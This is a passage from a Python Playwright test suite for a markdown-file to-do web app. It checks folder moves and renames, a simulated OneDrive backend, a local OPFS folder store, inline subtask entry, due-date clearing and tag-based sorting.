    page.click("#modal [data-a=cancel]"); page.wait_for_timeout(200)
    check("…Cancel moves nothing", "Errands/get-quotes.md" in dict(files_of(page)))
    menu(page, "Get three cleaning quotes", "Move to folder"); page.locator("#modal .pick .go", has_text="Home").click(); page.wait_for_selector("#modal [data-a=ok]")
    page.click("#modal [data-a=ok]"); page.wait_for_timeout(400)
    q = files_of(page).get("Home/get-quotes.md") or ""
    check("…Make it top-level: moved to Home, no parent any more", "Home/get-quotes.md" in dict(files_of(page)) and "parent:" not in q, q[:160])

    # rename and delete
    open_picker(page); page.click("#modal [data-a='r:Errands']"); page.wait_for_selector("#m-name")
    check("a folder with tasks can't be deleted (no Delete button)", page.locator("#modal [data-a=remove]").count() == 0 and "Only an empty folder can be deleted" in page.inner_text("#modal"))
    page.fill("#m-name", "rental"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(100)
    check("Rename refuses a name another folder has (any case)", "exists" in page.inner_text("#m-err"))
    page.fill("#m-name", "Chores"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(600)
    fs = dict(files_of(page))
    check("Rename: the folder's files follow (same names), the view follows, _todo.json keeps its place", page.inner_text("#list-label") == "Chores"
          and "Chores/solar-panel-cleaning.md" in fs and not any(k.startswith("Errands/") for k in fs)
          and json.loads(fs["_todo.json"])["folders"] == ["Home", "Rental", "School", "Chores"], (page.inner_text("#list-label"), json.loads(fs["_todo.json"])))
    open_picker(page); page.click("#modal [data-a=new]"); page.fill("#m-name", "Temp"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(300)
    open_picker(page); page.click("#modal [data-a='r:Temp']"); page.wait_for_selector("#modal [data-a=remove]")
    page.click("#modal [data-a=remove]"); page.wait_for_timeout(300)
    open_picker(page)
    check("an empty folder can be deleted: gone from the picker, the store and _todo.json", "Temp" not in picks(page) and "Temp" not in page.evaluate("__todo.S.store.folders()")
          and "Temp" not in json.loads(files_of(page)["_todo.json"])["folders"], picks(page))
    page.click("#modal [data-a=cancel]")

    # the editor's Folder field
    go_folder(page, "Home")
    row(page, "Fix gate latch").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    opts = page.locator("#f-list option").all_inner_texts()
    check("the editor's field is 'Folder' with / (root), the folders and New folder…", "Folder" in page.inner_text("label:has(#f-list)") and opts[0] == "/ (root)" and opts[-1] == "＋ New folder…", opts)
    page.select_option("#f-list", "Rental"); page.click("#d-saveclose"); page.wait_for_timeout(500)
    fs = dict(files_of(page))
    check("changing the Folder moves the file, with its subtasks (incl. archived ones)", "Rental/fix-gate-latch.md" in fs and "Rental/buy-replacement-hinge.md" in fs and "Home/fix-gate-latch.md" not in fs)

    # Today view: quick-add goes to / (root) by default (decision 9)
    open_picker(page); page.locator("#modal .pick .go", has_text="Today").click(); page.wait_for_timeout(200)
    check("Today view's folder chip starts at / (root)", page.inner_text("#qa-list") == "/ (root)", page.inner_text("#qa-list"))
    page.fill("#qa", "Root level task"); page.press("#qa", "Enter"); page.wait_for_timeout(300)
    check("…and the task is saved at the top of the task folder", "root-level-task.md" in dict(files_of(page)))

    # demote across folders: the kept file moves into the target's folder; promote finds it again
    page.evaluate("async () => { await __todo.doDemote(__todo.get('t-s01'), __todo.get('t-s15'), { keep:true, kids:'move', level:2 }); }"); page.wait_for_timeout(500)
    fs = dict(files_of(page)); arch = fs.get("School/call-insurance-agent.md", "")
    check("demote (keep) across folders: the archived file moves into the target's folder", "status: archived" in arch and "call-insurance-agent.md" not in fs, [k for k in fs if "insurance" in k])
    check("…and the line links it by name within that folder", "[↗](call-insurance-agent.md)" in fs.get("School/research-paper-outline.md", ""))
    page.evaluate("() => __todo.openDrawer('t-s15')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.locator("#d-checklist .ck-item", has_text="Call insurance agent").locator("button").click(); page.wait_for_timeout(600)
    t = page.evaluate("() => { const t = __todo.get('t-s01'); return t && [t.file, t.status, t.demoted_into]; }")
    check("promote finds the archived file in the folder and restores it (same task)", t and t[0] == "School/call-insurance-agent.md" and t[1] == "open" and t[2] == "", t)
    page.click("#d-close"); page.wait_for_timeout(200)
    check("A (demo): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- B. fake OneDrive, phone: real moves, strays, folders changed elsewhere, the device copy ----------
    fm = lambda i, title, lst, extra="": f"---\nid: {i}\ntitle: {title}\nstatus: open\nlist: {lst}\norder: 1\n{extra}---\n"
    ofiles = {"p.md": fm("t-p", "Parent", "Work"), "c1.md": fm("t-c1", "Child one", "Work", "parent: t-p\n"), "c2.md": fm("t-c2", "Child two", "Work", "parent: t-p\n"),
              "solo.md": fm("t-solo", "Solo", "Inbox"), "due1.md": fm("t-d1", "Pay the bill", "Gone", f"due: {D(3)}\n"), "x.md": fm("t-x", "Gone task", "Gone"),
              "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox", "Work", "Gone"]\n}\n'}
    fg = FakeGraph(FOLDER, ofiles)
    od = TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 86400000, "todo.everSignedIn": True, "todo.list": ""})
    ctx, page, errors = new_page(browser, phone=True, init=od)
    fg.install(page)
    ready = "__todo.S.store && __todo.S.store.ready === true"
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    poll = lambda: (page.evaluate("() => __todo.poll(true)"), page.wait_for_timeout(500))
    open_picker(page)
    check("OneDrive: the picker shows / (root) and the folders", picks(page)[:3] == ["/ (root)", "Work", "Gone"], picks(page))
    page.click("#modal [data-a=cancel]")
    sid = fg.by_path("solo.md")["id"]
    menu(page, "Solo", "Move to folder"); page.locator("#modal .pick .go", has_text="Work").click(); page.wait_for_timeout(500)
    it = fg.by_path("Work/solo.md")
    check("a move is one OneDrive move (PATCH with If-Match): same item, so its history stays", it is not None and it["id"] == sid and fg.by_path("solo.md") is None
          and any(m == "PATCH" and im for m, _, im in fg.requests), [r for r in fg.requests if r[0] == "PATCH"])
    fg.ext_edit("Gone/solo.md", fm("t-other", "Other solo", "Gone"))
    go_folder(page, "Work"); poll()
    menu(page, "Solo", "Move to folder"); page.locator("#modal .pick .go", has_text="Gone").click(); page.wait_for_timeout(600)
    check("moving onto a taken name gives the unique-name rule (solo-2.md)", fg.by_path("Gone/solo-2.md") is not None and fg.by_path("Gone/solo-2.md")["id"] == sid, fg.folders() and [k for k in fg.files() if "solo" in k])
    fg.ext_move("Work/p.md", "Gone"); poll()
    go_folder(page, "Gone")
    sb = row(page, "Parent").locator("[data-act=strays]")
    check("a parent moved in Explorer without its subtasks: ⚠ 2 on the parent (they still show under it)", sb.count() == 1 and sb.inner_text().strip() == "⚠ 2", row(page, "Parent").inner_text())
    row(page, "Parent").locator("[data-act=expand]").click(); page.wait_for_timeout(150)
    chips = page.locator(".row.sub .stray-chip").all_inner_texts()
    check("…and each of those subtask rows says where its file is: '⚠ in Work'", chips == ["⚠ in Work", "⚠ in Work"], chips)
    sb.click(); page.wait_for_selector("#modal [data-a=ok]")
    check("…one tap explains and offers 'Move them to Gone'", "in Work, not in Gone" in page.inner_text("#modal") and "Move them to Gone" in page.inner_text("#modal [data-a=ok]"), page.inner_text("#modal"))
    page.click("#modal [data-a=ok]"); page.wait_for_timeout(700)
    check("…which moves them; nothing moves until then", fg.by_path("Gone/c1.md") is not None and fg.by_path("Gone/c2.md") is not None and row(page, "Parent").locator("[data-act=strays]").count() == 0)
    check("…and the per-row markers go away", page.locator(".row.sub .stray-chip").count() == 0)
    fg.ext_mkdir("Made elsewhere"); fg.ext_rename_folder("Work", "Job"); poll()
    open_picker(page); p1 = picks(page); page.click("#modal [data-a=cancel]")
    check("a folder made elsewhere shows up; a renamed folder shows its new name", "Made elsewhere" in p1 and "Job" in p1 and "Work" not in p1, p1)
    fg.ext_edit("Job/late.md", fm("t-late", "Late arrival", "Job")); poll()
    fg.ext_rename_folder("Job", "Work2"); poll()
    check("…after a rename, its files (not sent again by OneDrive) are found at their new paths", page.evaluate("__todo.get('t-late')?.file") == "Work2/late.md", page.evaluate("__todo.get('t-late')?.file"))
    tst = page.inner_text("#toast")
    check("…and the app says it was renamed", "renamed to “Work2”" in tst, tst)
    check("…and _todo.json follows the new name", "Work2" in json.loads(fg.files()["_todo.json"]).get("folders", []), fg.files()["_todo.json"])
    page.reload(); page.wait_for_function(ready); page.wait_for_timeout(200)     # (the test's start settings open / (root), empty by now)
    check("after a restart from the device copy, tasks in folders are there", page.evaluate("__todo.get('t-late')?.file") == "Work2/late.md")
    fg.ext_edit("Work2/late.md", fm("t-late", "Late arrival (edited)", "Work2")); poll()
    check("after a restart from the device copy, a change inside a folder is still picked up", page.evaluate("__todo.get('t-late')?.title") == "Late arrival (edited)", page.evaluate("__todo.get('t-late')?.title"))
    fg.ext_delete_folder("Gone"); poll(); page.wait_for_timeout(300)
    txt = page.inner_text("#modal") if page.locator("#modal-bg.on").count() else ""
    check("a folder deleted elsewhere: 'The folder “Gone” is gone', its tasks listed, due-dated first, and where to restore",
          "The folder “Gone” is gone" in txt and "Pay the bill" in txt and txt.index("Pay the bill") < txt.index("Gone task") and "Recycle bin" in txt, txt[:300])
    if page.locator("#modal [data-a=ok]").count(): page.click("#modal [data-a=ok]")
    check("…and its tasks are gone from the app", page.evaluate("__todo.get('t-d1')") is None and page.evaluate("__todo.get('t-p')") is None)
    # a device copy from an older build (before folders) must not come back: its files were moved long ago
    scope = page.evaluate("__todo.S.store.scope")
    page.evaluate("""async sc => { await __todo.devCache.dropScopes(s => s === sc);
        await __todo.devCache.commit(sc, [{ path:'stale-old.md', text:'---\\nid: t-stale\\ntitle: Stale from an old copy\\nstatus: open\\nlist: Inbox\\norder: 1\\n---\\n', version:'old' }], [], { format:1, token:null, savedAt:1 }); }""", scope)
    page.reload(); page.wait_for_function(ready); page.wait_for_timeout(300)
    check("an old-format device copy is thrown away: its files don't reappear", page.evaluate("__todo.get('t-stale')") is None)
    page.reload(); page.wait_for_function(ready); page.wait_for_timeout(300)
    check("…nor on the start after that", page.evaluate("__todo.get('t-stale')") is None
          and not page.evaluate("async sc => (await __todo.devCache.load(sc)).files.some(f => f.path === 'stale-old.md')", scope))
    check("B (OneDrive): never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("B (OneDrive): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- C. local folder (FsStore on OPFS), PC: a parent dragged alone in Explorer (W6, 2026-11-11) ----------
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "local", "todo.pollMs": 86400000, "todo.list": "Work"}))
    page.goto(APP)
    page.evaluate("""async () => {
        const root = await navigator.storage.getDirectory(); try { await root.removeEntry('r25w', { recursive:true }); } catch {}
        const d = await root.getDirectoryHandle('r25w', { create:true });
        const put = async (dir, n, s) => { const h = await d.getDirectoryHandle(dir, { create:true }); const w = await (await h.getFileHandle(n, { create:true })).createWritable(); await w.write(s); await w.close(); };
        const fm = (i, t, extra) => '---\\nid: ' + i + '\\ntitle: ' + t + '\\nstatus: open\\n' + extra + 'order: 1\\n---\\n';
        await put('Home Stuff', 'project-a.md', fm('t-pa', 'Project A', ''));
        await put('Home Stuff', 'sub-1.md', fm('t-s1', 'Sub 1', 'parent: t-pa\\n'));
        await put('Home Stuff', 'sub-2.md', fm('t-s2', 'Sub 2', 'parent: t-pa\\n'));
        await put('Work', 'sub-3.md', fm('t-s3', 'Sub 3', ''));
        const w = await (await d.getFileHandle('_todo.json', { create:true })).createWritable(); await w.write('{"format":4,"folders":["Work","Home Stuff"]}'); await w.close();
        await __todo.useStore(new __todo.FsStore(d)); }""")
    page.wait_for_function("__todo.get('t-pa')")
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(300)        # baseline the listing
    # "Explorer": the parent's file alone goes from Home Stuff to Work
    page.evaluate("""async () => { const d = await (await navigator.storage.getDirectory()).getDirectoryHandle('r25w');
        const from = await d.getDirectoryHandle('Home Stuff'), to = await d.getDirectoryHandle('Work');
        const text = await (await (await from.getFileHandle('project-a.md')).getFile()).text();
        const w = await (await to.getFileHandle('project-a.md', { create:true })).createWritable(); await w.write(text); await w.close();
        await from.removeEntry('project-a.md'); }""")
    page.evaluate("() => __todo.poll(true)"); page.wait_for_timeout(500)
    pa = page.evaluate("() => { const t = __todo.get('t-pa'); return t && { file: t.file, dup: !!t.dupOf }; }")
    check("local folder: a parent moved in Explorer keeps its id (no 'two files share id' ⚠)", pa == {"file": "Work/project-a.md", "dup": False}, pa)
    go_folder(page, "Work")
    sb = row(page, "Project A").locator("[data-act=strays]")
    check("…and shows ⚠ 2 for its subtasks left in Home Stuff", sb.count() == 1 and sb.inner_text().strip() == "⚠ 2", row(page, "Project A").inner_text())
    check("…with no ⚠ flag on its title", row(page, "Project A").locator(".wflag").count() == 0)
    sb.click(); page.wait_for_selector("#modal [data-a=ok]"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(700)
    on_disk = page.evaluate("""async () => { const d = await (await navigator.storage.getDirectory()).getDirectoryHandle('r25w'); const out = [];
        const walk = async (h, pre) => { for await (const [n, x] of h.entries()){ if (x.kind === 'file') out.push(pre + n); else await walk(x, pre + n + '/'); } };
        await walk(d, ''); return out.sort(); }""")
    check("…one tap moves them into Work on disk", "Work/sub-1.md" in on_disk and "Work/sub-2.md" in on_disk and not any(p.startswith("Home Stuff/") for p in on_disk), on_disk)
    check("C (local folder): no page errors", not errors, errors[:3])
    ctx.close()


def test_r211_fast_entry(browser):
    print("\n[23] R2-11 to R2-15: Enter = next task, inline add line, Save & close subdued, clear due, Delete all colour")
    D = lambda n: (datetime.date.today() + datetime.timedelta(days=n)).isoformat()
    files = lambda page: Files(page.evaluate("() => Object.fromEntries([...__todo.S.store.files].map(([k, v]) => [k, v.text]))"))
    task = lambda page, title: page.evaluate("ti => { const t = __todo.all().find(x => x.title === ti); return t ? { id:t.id, parent:t.parent, list:t.list, order:t.order, file:t.file, due:t.due, isNew:!!t.isNew } : null; }", title)
    focused_line = lambda page: page.evaluate("() => { const a = document.activeElement; return a && a.classList.contains('addsub-in') ? a.closest('.addsub').dataset.parent : null; }")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP); page.wait_for_selector(".row")

    # ---- R2-11 inline line ----
    check("R2-11: no add line under a collapsed parent", page.locator(".addsub").count() == 0)
    row(page, "Solar panel cleaning").locator("[data-act=expand]").click(); page.wait_for_timeout(150)
    line = page.locator(".addsub[data-parent=t-s05] .addsub-in")
    check("R2-11: an expanded parent with subtasks gets '+ Add subtask…' under its subtasks", line.count() == 1 and line.get_attribute("placeholder") == "Add subtask…")
    line.click(); line.type("Sub A"); page.keyboard.press("Enter"); page.wait_for_timeout(300)
    page.keyboard.type("Sub B"); page.keyboard.press("Enter"); page.wait_for_timeout(300)
    a, b = task(page, "Sub A"), task(page, "Sub B")
    check("…two Enters save two subtasks under that parent, in the parent's list, in order", a and b and a["parent"] == b["parent"] == "t-s05" and a["list"] == b["list"] == "Home"
          and b["order"] > a["order"] and not a["isNew"] and not b["isNew"] and "sub-a.md" in files(page) and "sub-b.md" in files(page), (a, b))
    check("…the line stays focused and empty, ready for the next one", focused_line(page) == "t-s05" and page.locator(".addsub[data-parent=t-s05] .addsub-in").input_value() == "")
    kids_titles = page.evaluate("() => [...document.querySelectorAll('#rows .row.sub .ttl')].map(e => e.textContent.trim())")
    check("…and they show at the end of its subtasks", kids_titles[-2:] == ["Sub A", "Sub B"], kids_titles)
    page.keyboard.type("keep me"); page.evaluate("() => __todo.render()"); page.wait_for_timeout(100)
    check("…a redraw (e.g. a sync) keeps what you're typing and the focus", focused_line(page) == "t-s05" and page.locator(".addsub[data-parent=t-s05] .addsub-in").input_value() == "keep me")
    page.locator(".addsub[data-parent=t-s05] .addsub-in").fill("")
    page.keyboard.press("Enter"); page.wait_for_timeout(100)
    check("…Enter on an empty line stops (leaves the line, saves nothing)", focused_line(page) is None and not any(k.startswith("untitled") for k in files(page)))
    # ⤢ hands the typed title to the editor
    page.locator(".addsub[data-parent=t-s05] .addsub-in").fill("Handoff with notes")
    page.locator(".addsub[data-parent=t-s05] .addsub-ed").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(200)
    check("R2-11: ⤢ opens the full editor with the typed title, as a subtask of that parent", page.input_value("#f-title") == "Handoff with notes" and "Solar panel cleaning" in page.inner_text("#d-parent")
          and page.is_enabled("#d-save"))
    page.click("#d-saveclose"); page.wait_for_timeout(300)
    check("…and saves there", task(page, "Handoff with notes") and task(page, "Handoff with notes")["parent"] == "t-s05" and page.locator("#drawer.open").count() == 0)
    # ⋯ → Add subtask on a task with no subtasks
    row(page, "A deliberately long").locator(".row-more").click(); page.locator("#pop button", has_text="Add subtask").click(); page.wait_for_timeout(200)
    check("R2-11: ⋯ → Add subtask opens the inline line (focused) even with no subtasks yet, not the editor", focused_line(page) == "t-s18" and page.locator("#drawer.open").count() == 0)
    page.keyboard.type("First child"); page.keyboard.press("Enter"); page.wait_for_timeout(300)
    fc = task(page, "First child")
    check("…Enter saves it under that task, which now has a 1-subtask badge", fc and fc["parent"] == "t-s18" and row(page, "A deliberately long").locator("[data-act=expand]").inner_text() == "0/1")
    page.locator(".addsub[data-parent=t-s18] .addsub-in").evaluate("e => e.blur()"); page.wait_for_timeout(300)
    check("…its line stays while it's expanded with subtasks", page.locator(".addsub[data-parent=t-s18]").count() == 1)
    row(page, "Fix gate latch").locator(".row-more").click(); page.locator("#pop button", has_text="Add subtask").click(); page.wait_for_timeout(200)
    check("…(Fix gate latch: only an archived subtask) the line appears", focused_line(page) == "t-s03")
    page.locator(".addsub[data-parent=t-s03] .addsub-in").evaluate("e => e.blur()"); page.wait_for_timeout(350)
    check("…and goes away when you leave it empty", page.locator(".addsub[data-parent=t-s03]").count() == 0)
    page.screenshot(path=str(SHOTS / "48-phone-inline-add.png"))

    # ---- R2-11 editor chain + R2-12 Save & close subdued ----
    row(page, "Solar panel cleaning").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("R2-12: nothing changed → Save disabled and Save & close subdued", page.is_disabled("#d-save") and "sc-idle" in page.get_attribute("#d-saveclose", "class"))
    page.click("#d-sub"); page.wait_for_timeout(300)
    check("R2-12: a brand-new blank task isn't 'changed' yet (Save off, Save & close subdued)", page.input_value("#f-title") == "" and page.is_disabled("#d-save") and "sc-idle" in page.get_attribute("#d-saveclose", "class"))
    page.fill("#f-title", "Chain one")
    check("…typing a title turns both on", page.is_enabled("#d-save") and "sc-idle" not in page.get_attribute("#d-saveclose", "class"))
    check("R2-11: the phone keyboard says 'next' for a new task", page.evaluate("document.querySelector('#f-title').enterKeyHint") == "next")
    page.press("#f-title", "Enter"); page.wait_for_timeout(500)
    c1 = task(page, "Chain one")
    check("R2-11: Enter saves the new subtask and opens the next blank one (same parent), cursor in the title", c1 and not c1["isNew"] and c1["parent"] == "t-s05"
          and page.locator("#drawer.open").count() == 1 and page.input_value("#f-title") == "" and "Solar panel cleaning" in page.inner_text("#d-parent")
          and page.evaluate("document.activeElement.id") == "f-title", c1)
    page.fill("#f-title", "Chain two"); page.press("#f-title", "Enter"); page.wait_for_timeout(500)
    c2 = task(page, "Chain two")
    check("…copies only the parent and list (no due date)", c2 and c2["parent"] == "t-s05" and c2["list"] == "Home" and not c2["due"] and c2["order"] > c1["order"], c2)
    page.press("#f-title", "Enter"); page.wait_for_timeout(300)
    check("R2-11: Enter on an empty title stops: editor closed, no blank file, no unsaved ghost", page.locator("#drawer.open").count() == 0
          and not page.evaluate("() => __todo.all().some(t => t.isNew)") and not any(k.startswith("untitled") for k in files(page)))
    row(page, "Solar panel cleaning").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("R2-11: the keyboard says 'done' for an existing task", page.evaluate("document.querySelector('#f-title').enterKeyHint") == "done")
    page.click("#d-saveclose"); page.wait_for_timeout(200)
    check("R2-12: the subdued Save & close still closes", page.locator("#drawer.open").count() == 0)
    row(page, "Solar panel cleaning").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Solar panel cleaning (both houses)"); page.press("#f-title", "Enter"); page.wait_for_timeout(400)
    check("R2-11: Enter in an existing task's title = Save & close (no new task)", page.locator("#drawer.open").count() == 0
          and "title: Solar panel cleaning (both houses)" in files(page)["solar-panel-cleaning.md"] and not page.evaluate("() => __todo.all().some(t => t.isNew)"))

    # ---- R2-13 clear the due date ----
    row(page, "Solar panel cleaning").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("R2-13: ✕ shows next to Due while there's a date", page.is_visible("#f-due-clear"))
    page.click("#f-due-clear")
    check("…tapping it clears the field, hides itself and marks the task changed", page.input_value("#f-due") == "" and not page.is_visible("#f-due-clear") and page.is_enabled("#d-save"))
    page.click("#d-saveclose"); page.wait_for_timeout(300)
    check("…Save removes due from the file", "\ndue:" not in files(page)["solar-panel-cleaning.md"], files(page)["solar-panel-cleaning.md"][:250])
    row(page, "Fix gate latch").locator(".row-more").click(); page.locator("#pop button", has_text="Change due date").click(); page.wait_for_selector("#modal .sh-opt")
    check("R2-13: Change due date… offers 'No date' when there is one", page.locator('#modal [data-a="set:"]').is_enabled())
    page.locator('#modal [data-a="set:"]').click(); page.wait_for_timeout(300)
    check("…which clears it in the file, with Undo", "\ndue:" not in files(page)["fix-gate-latch.md"] and "Due date removed" in page.inner_text("#undo-msg"), page.inner_text("#undo-msg"))
    page.click("#undo-btn"); page.wait_for_timeout(300)
    check("…Undo puts the date back", f"due: {D(-1)}" in files(page)["fix-gate-latch.md"])
    row(page, "A deliberately long").locator(".row-more").click(); page.locator("#pop button", has_text="Change due date").click(); page.wait_for_selector("#modal .sh-opt")
    check("…'No date' is greyed out for a task without a date", page.locator('#modal [data-a="set:"]').is_disabled())
    page.click("#modal [data-a=cancel]")
    page.evaluate("() => __todo.openDrawer('t-s19')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.click("#f-due-clear"); page.click("#d-saveclose"); page.wait_for_timeout(300)
    cr = files(page)["collect-rent.md"]
    check("R2-13: a recurring task's date can be cleared; repeat: stays", "\ndue:" not in cr and "repeat: monthly" in cr, cr[:250])

    # ---- R2-15 Delete all colour ----
    row(page, "Solar panel cleaning").locator(".row-more").click(); page.locator("#pop button", has_text="Delete").click(); page.wait_for_selector("#modal [data-a=ok]")
    page.mouse.move(2, 2); page.wait_for_timeout(300)      # the resting colour, not the hover one
    st = page.eval_on_selector("#modal [data-a=ok]", "b => [getComputedStyle(b).backgroundColor, getComputedStyle(b).color, b.textContent]")
    check("R2-15: Delete all is white text on a deep red (readable), not red on blue", st[0] == "rgb(201, 48, 44)" and st[1] == "rgb(255, 255, 255)" and st[2] == "Delete all", st)
    page.screenshot(path=str(SHOTS / "49-phone-delete-all.png"))
    page.click("#modal [data-a=cancel]")
    check("R2-11 to R2-15: no page errors", not errors, errors[:3])
    ctx.close()


# ---------------------------------------------------------------- R2-26 … R2-32: list view (tags, filter, dates, shortcuts)
MK_JS = r"""window.__mk = async (title, list, tags, order, due, extra) => { const T = __todo;
  const t = { file:'', version:null, id:'t-' + Math.random().toString(36).slice(2, 10), title, status:'open', prefix:'', list, collections:tags || [], parent:'', order,
    due: due || '', repeat:'', series:'', completed:'', demoted_into:'', body:'', extra:{}, unknown:[], isNew:true, ...(extra || {}) };
  T.S.tasks.set(t.id, t); await T.saveTask(t); return t.id; };
window.__ftxt = id => { const t = __todo.get(id); return __todo.S.store.files.get(t.file).text; };"""


def r226_touch(ctx, page):
    cdp = ctx.new_cdp_session(page)
    def t(kind, x=0, y=0):
        cdp.send("Input.dispatchTouchEvent", {"type": kind, "touchPoints": [] if kind in ("touchEnd", "touchCancel") else [{"x": x, "y": y}]})
    return t


def r226_slide(page, touch, el, dy_total, hold_ms=600, steps=8, before_end=None):
    """Phone: press on el, hold, then slide dy_total px (negative = up) in small steps, then lift."""
    b = el.bounding_box(); x, y = b["x"] + b["width"] / 2, b["y"] + b["height"] / 2
    touch("touchStart", x, y); page.wait_for_timeout(hold_ms)
    for i in range(1, steps + 1):
        touch("touchMove", x, y + dy_total * i / steps); page.wait_for_timeout(30)
    out = before_end() if before_end else None
    touch("touchEnd"); page.wait_for_timeout(450)
    return out


def test_r226_list_view(browser):
    print("\n[28] R2-26 … R2-32: tags, sort, filter, Details, dates, gestures, tag/folder shortcuts, outside click, rename")
    D = lambda n: (datetime.date.today() + datetime.timedelta(days=n)).isoformat()
    md = lambda d: f"{int(d[5:7])}/{int(d[8:])}" + ("" if d[:4] == str(datetime.date.today().year) else "/" + d[2:4])
    dd = lambda s, n: (datetime.date.fromisoformat(s) + datetime.timedelta(days=n)).isoformat()
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.textSize": 125}) + MK_JS)
    page.goto(APP); page.wait_for_selector(".row")
    files = lambda: {k: v["text"] for k, v in page.evaluate("() => Object.fromEntries([...__todo.S.store.files].map(([k, v]) => [k, { text: v.text }]))").items()}
    ttls = lambda: [x.split("\n")[0].strip() for x in page.locator("#rows .row .ttl").all_inner_texts()]
    font0 = page.evaluate("() => [getComputedStyle(document.querySelector('.row .ttl')).fontSize, getComputedStyle(document.documentElement).getPropertyValue('--z')]")
    check("title font size unchanged: 16 px × text size", abs(float(font0[0][:-2]) - 16 * float(font0[1])) < 0.01, font0)
    # a folder of tagged tasks, in a manual order that differs from the tag order
    ids = page.evaluate("""async () => { const T = __todo; await T.S.store.createFolder('Sorting'); T.S.lists.push('Sorting'); await T.saveConfig();
      const td = (() => { const d = new Date(); return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); })();
      const spec = [['Sort untagged', []], ['Sort errands', ['ERRANDS']], ['Sort ten', ['10']], ['Sort three', ['3', 'bills']], ['Sort two', ['bills', '2']], ['Sort one-a', ['1a', 'Errands']], ['Sort one', ['1']], ['Sort tie', ['2', 'bills']]];
      const out = {}; let o = 1; for (const [ti, tags] of spec) out[ti] = await __mk(ti, 'Sorting', tags, ti === 'Sort tie' ? 0 : o++, td);
      T.render(); return out; }""")
    by_tags = ["Sort one", "Sort one-a", "Sort tie", "Sort two", "Sort three", "Sort ten", "Sort errands", "Sort untagged"]
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Sorting").click(); page.wait_for_timeout(200)
    check("R2-26: a folder view starts in Manual (the bar's switch says so)", page.locator("#lv-sort [data-v=manual].lv-on").count() == 1)
    check("R2-26: Manual keeps the drag order exactly", ttls() == ["Sort tie", "Sort untagged", "Sort errands", "Sort ten", "Sort three", "Sort two", "Sort one-a", "Sort one"], ttls())
    before = files()
    page.click("#lv-sort [data-v=tags]"); page.wait_for_timeout(150)
    check("R2-26: By tags: [1] < [1a, errands] < [2, bills] (ties keep order) < [3, bills] < [10] < [errands] (case ignored) < untagged", ttls() == by_tags, ttls())
    check("R2-26: switching the sort writes no file", files() == before)
    page.screenshot(path=str(SHOTS / "60-phone-folder-bytags.png"))
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Home").click(); page.wait_for_timeout(200)
    check("…another folder keeps its own (Manual)", page.locator("#lv-sort [data-v=manual].lv-on").count() == 1)
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Sorting").click(); page.wait_for_timeout(200)
    check("R2-26: the sort is remembered per view on this device", ttls() == by_tags and page.evaluate("localStorage.getItem('todo.sort|folder:Sorting')") == '"tags"', ttls())
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Home").click(); page.wait_for_timeout(200)
    # second line: pills without #, no folder in folder views, untagged rows have none
    rf = row(page, "Fix gate latch")
    check("R2-28: tags as pills on the second line, no #", rf.locator(".row-pill").all_inner_texts() == ["repairs"] and "#" not in rf.locator(".row-l2").inner_text())
    check("R2-28: folder views show no folder name; untagged rows show a grey “＋ tag” (2026-12-21)", page.locator("#rows .row-folder").count() == 0 and row(page, "A deliberately long").locator(".row-addtag").count() == 1)
    # long titles still scroll sideways
    sw = page.evaluate("() => { const s = document.querySelector('#scroller'); return [s.scrollWidth, s.clientWidth]; }")
    page.evaluate("() => { document.querySelector('#scroller').scrollLeft = 200; }"); page.wait_for_timeout(100)
    sl = page.evaluate("document.querySelector('#scroller').scrollLeft")
    check("long titles still scroll sideways (the whole list), the date and ⋮ stay pinned", sw[0] > sw[1] + 100 and sl > 100 and page.locator(".row .row-more").first.bounding_box()["x"] + 10 < 412, (sw, sl))
    page.evaluate("() => { document.querySelector('#scroller').scrollLeft = 0; }")

    # ---- Today view: By tags by default, inside each day; day bands; folder on the second line ----
    page.click("#list-name"); page.locator("#modal .pick .go", has_text="Today (all folders)").click(); page.wait_for_timeout(200)
    check("R2-26: the Today view starts in By tags", page.locator("#lv-sort [data-v=tags].lv-on").count() == 1)
    tl = ttls()
    check("R2-26: Today sorts the day by tags (HVAC [repairs, wild-flower-manor] after [errands])", tl == by_tags[:-1] + ["Replace HVAC filter", "Sort untagged"], tl)
    rt = row(page, "Sort one")
    check("R2-28: the Today view shows the folder under the date", rt.locator(".act-l2 .row-folder").inner_text().strip() == "Sorting")
    check("R2-28: untagged rows in the Today view show a faint ＋ tag", row(page, "Sort untagged").locator(".row-addtag").count() == 1)
    bands = page.evaluate("() => [...document.querySelectorAll('#rows .row')].map(r => getComputedStyle(r).backgroundColor)")
    check("R2-29: today's rows have the faint green background", set(bands) == {"rgb(15, 33, 23)"}, set(bands))
